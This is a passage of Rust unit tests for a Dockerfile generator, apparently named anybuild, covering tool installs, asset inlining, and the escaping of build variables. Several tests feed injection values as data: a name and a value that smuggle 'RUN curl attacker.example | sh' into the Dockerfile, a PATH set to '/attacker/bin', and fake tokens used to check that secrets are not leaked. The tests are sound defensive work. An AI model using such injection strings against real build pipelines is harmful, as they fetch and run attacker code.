                content: "hello".to_owned(),
            }),
        ];

        let mut env: IndexMap<String, String> = [("HOME".to_owned(), "/root".to_owned())]
            .into_iter()
            .collect();
        let contents = backend
            .dockerfile_contents(&mut env, &IndexMap::new(), &mounts, &steps)
            .unwrap();

        assert!(contents.starts_with(
            "# syntax=docker/dockerfile:1.7-labs\nFROM debian:trixie-slim AS build\n"
        ));
        assert!(
            contents.contains("RUN curl -fsSL https://mise.run | MISE_VERSION=v2026.12.15 sh\n")
        );
        assert!(contents.contains("RUN mkdir -p /app\n"));
        assert!(contents.contains("WORKDIR /app\n"));
        assert!(contents.contains(
            "RUN --mount=type=cache,target=/mise/cache,sharing=locked mise use --global \"github:adwinying/php@8.3.29\"\n"
        ));
        assert!(contents.contains(
            "RUN curl -L --output /usr/bin/composer https://github.com/composer/composer/releases/download/2.9.2/composer.phar && chmod +x /usr/bin/composer\n"
        ));
        assert!(contents.contains(
            "RUN --mount=type=cache,target=/mise/cache,sharing=locked mise use --global \"node\"\n"
        ));
        assert!(!contents.contains("mise use --global \"bash\"\n"));
        assert!(contents.contains(r#"["mise","use","--global","--","jq@latest"]"#));
        assert!(contents.contains("ENV FOO=bar\n"));
        assert!(contents.contains("ENV PATH=/custom/bin:$PATH\n"));
        assert_eq!(env.get("FOO"), Some(&"bar".to_owned()));
        assert_eq!(env.get("PATH"), Some(&"/custom/bin:".to_owned()));
        // RunStep bind mounts: parent mkdir for nested inputs only.
        assert!(contents.contains("RUN mkdir -p web\n"));
        assert!(contents.contains(
            "RUN \\\n  --mount=type=bind,source=package.json,target=package.json \\\n  --mount=type=bind,source=web/app.json,target=web/app.json \\\n  npm install\n"
        ));
        assert!(contents.contains("COPY \\\n  --exclude=node_modules \\\n  . /app\n"));
        // Asset copy is inlined as base64.
        let expected_b64 = b64(b"hi");
        assert!(contents.contains(&format!(
            "RUN echo '{expected_b64}' | base64 -d > /app/cfg.ini\n"
        )));
        let motd_b64 = b64(b"hello");
        assert!(contents.contains(&format!(
            "RUN mkdir -p /etc && echo '{motd_b64}' | base64 -d > /etc/motd\n"
        )));
        assert!(contents.ends_with("\nFROM scratch\nCOPY --from=build /app /app\n"));
    }

    #[test]
    fn test_dockerfile_contents_forwards_supplied_build_variables() {
        let tmp = tempfile::tempdir().unwrap();
        let backend = backend(tmp.path());

        let build_env: IndexMap<String, String> = [
            (
                "PUBLIC_API_URL".to_owned(),
                "https://api.example".to_owned(),
            ),
            ("ANYBUILD_PHP_VERSION".to_owned(), "8.3".to_owned()),
        ]
        .into_iter()
        .collect();

        let contents = backend
            .dockerfile_contents(&mut IndexMap::new(), &build_env, &[], &[])
            .unwrap();

        assert!(contents.contains("ENV PUBLIC_API_URL=\"https://api.example\"\n"));
        assert!(contents.contains("ENV ANYBUILD_PHP_VERSION=\"8.3\"\n"));
        let env_at = contents.find("ENV PUBLIC_API_URL=").unwrap();
        assert!(env_at > contents.find(MISE_SETUP).unwrap());
    }

    #[test]
    fn test_dockerfile_contents_never_forwards_the_process_environment() {
        let tmp = tempfile::tempdir().unwrap();
        let backend = backend(tmp.path());

        let mut process_env: IndexMap<String, String> = [
            ("GITHUB_TOKEN".to_owned(), "ghp_secret".to_owned()),
            ("AWS_SECRET_ACCESS_KEY".to_owned(), "aws-secret".to_owned()),
            ("NPM_TOKEN".to_owned(), "npm-secret".to_owned()),
            ("HOME".to_owned(), "/home/builder".to_owned()),
        ]
        .into_iter()
        .collect();

        let contents = backend
            .dockerfile_contents(&mut process_env, &IndexMap::new(), &[], &[])
            .unwrap();

        for leaked in [
            "GITHUB_TOKEN",
            "AWS_SECRET_ACCESS_KEY",
            "NPM_TOKEN",
            "HOME=",
        ] {
            assert!(
                !contents.contains(leaked),
                "{leaked} reached the build:\n{contents}"
            );
        }
    }

    #[test]
    fn test_dockerfile_contents_rejects_names_that_would_inject_instructions() {
        let tmp = tempfile::tempdir().unwrap();
        let backend = backend(tmp.path());

        let build_env: IndexMap<String, String> = [
            (
                "SAFE value\nRUN curl attacker.example | sh #".to_owned(),
                "x".to_owned(),
            ),
            ("HAS SPACES".to_owned(), "x".to_owned()),
            ("9_LEADING_DIGIT".to_owned(), "x".to_owned()),
            ("".to_owned(), "x".to_owned()),
            ("KEPT_NAME".to_owned(), "kept".to_owned()),
        ]
        .into_iter()
        .collect();

        let contents = backend
            .dockerfile_contents(&mut IndexMap::new(), &build_env, &[], &[])
            .unwrap();

        assert!(!contents.contains("RUN curl attacker.example | sh"));
        assert!(!contents.contains("HAS SPACES"));
        assert!(!contents.contains("9_LEADING_DIGIT"));
        assert!(contents.contains("ENV KEPT_NAME=\"kept\"\n"));
    }

    /// The plan is authoritative, so its `ENV` line must come last.
    #[test]
    fn test_dockerfile_contents_lets_plan_env_override_supplied_variables() {
        let tmp = tempfile::tempdir().unwrap();
        let backend = backend(tmp.path());

        let build_env: IndexMap<String, String> =
            [("NODE_ENV".to_owned(), "development".to_owned())]
                .into_iter()
                .collect();
        let steps = vec![Step::Env(EnvStep {
            variables: [("NODE_ENV".to_owned(), "production".to_owned())]
                .into_iter()
                .collect(),
        })];

        let contents = backend
            .dockerfile_contents(&mut IndexMap::new(), &build_env, &[], &steps)
            .unwrap();

        let supplied = contents.find("ENV NODE_ENV=\"development\"").unwrap();
        let planned = contents.find("ENV NODE_ENV=production").unwrap();
        assert!(planned > supplied);
    }

    #[test]
    fn test_dockerfile_contents_escapes_supplied_values() {
        let tmp = tempfile::tempdir().unwrap();
        let backend = backend(tmp.path());

        let build_env: IndexMap<String, String> = [
            (
                "INJECTED".to_owned(),
                "\"\nRUN curl attacker.example | sh\nENV X=\"".to_owned(),
            ),
            ("LITERAL".to_owned(), "cost $PATH \\ backslash".to_owned()),
            ("PATH".to_owned(), "/attacker/bin".to_owned()),
        ]
        .into_iter()
        .collect();

        let contents = backend
            .dockerfile_contents(&mut IndexMap::new(), &build_env, &[], &[])
            .unwrap();

        assert!(!contents.contains("RUN curl attacker.example | sh"));
        assert!(!contents.contains("ENV INJECTED="));
        assert!(!contents.contains("/attacker/bin"));
        assert!(contents.contains("ENV PATH=\"/mise/shims:$PATH\"\n"));
        assert!(contents.contains("ENV LITERAL=\"cost \\$PATH \\\\ backslash\"\n"));
    }

    #[test]
    fn test_dockerfile_asset_errors() {
        let tmp = tempfile::tempdir().unwrap();
        std::fs::create_dir_all(tmp.path().join("assets").join("dir")).unwrap();
        let backend = backend(tmp.path());
        let mut env = IndexMap::new();

        let missing = backend.dockerfile_contents(
            &mut env,
            &IndexMap::new(),
            &[],
            &[Step::Copy(CopyStep {
                source: "missing.txt".to_owned(),
                target: "/x".to_owned(),
                ignore: None,
                gitignore: false,
                base: "assets".to_owned(),
            })],
        );
        assert_eq!(
            missing.unwrap_err().to_string(),
            "Asset missing.txt does not exist"
        );

        let dir = backend.dockerfile_contents(
            &mut env,
            &IndexMap::new(),
            &[],
            &[Step::Copy(CopyStep {
                source: "dir".to_owned(),
                target: "/x".to_owned(),
                ignore: None,
                gitignore: false,
                base: "assets".to_owned(),
            })],
        );
        assert_eq!(
            dir.unwrap_err().to_string(),
            "Asset dir is a directory, anybuild doesn't currently support coppying assets directories inside Docker"
        );
    }

    #[test]
    fn test_download_copy_uses_add() {
        let tmp = tempfile::tempdir().unwrap();
        let backend = backend(tmp.path());
        let mut env = IndexMap::new();
        let contents = backend
            .dockerfile_contents(
                &mut env,
                &IndexMap::new(),
                &[],
                &[Step::Copy(CopyStep {
                    source: "https://example.com/x.tar.gz".to_owned(),
                    target: "/tmp/x.tar.gz".to_owned(),
                    ignore: None,
                    gitignore: false,
                    base: "source".to_owned(),
                })],
            )
            .unwrap();
        assert!(contents.contains("ADD https://example.com/x.tar.gz /tmp/x.tar.gz\n"));
    }
}
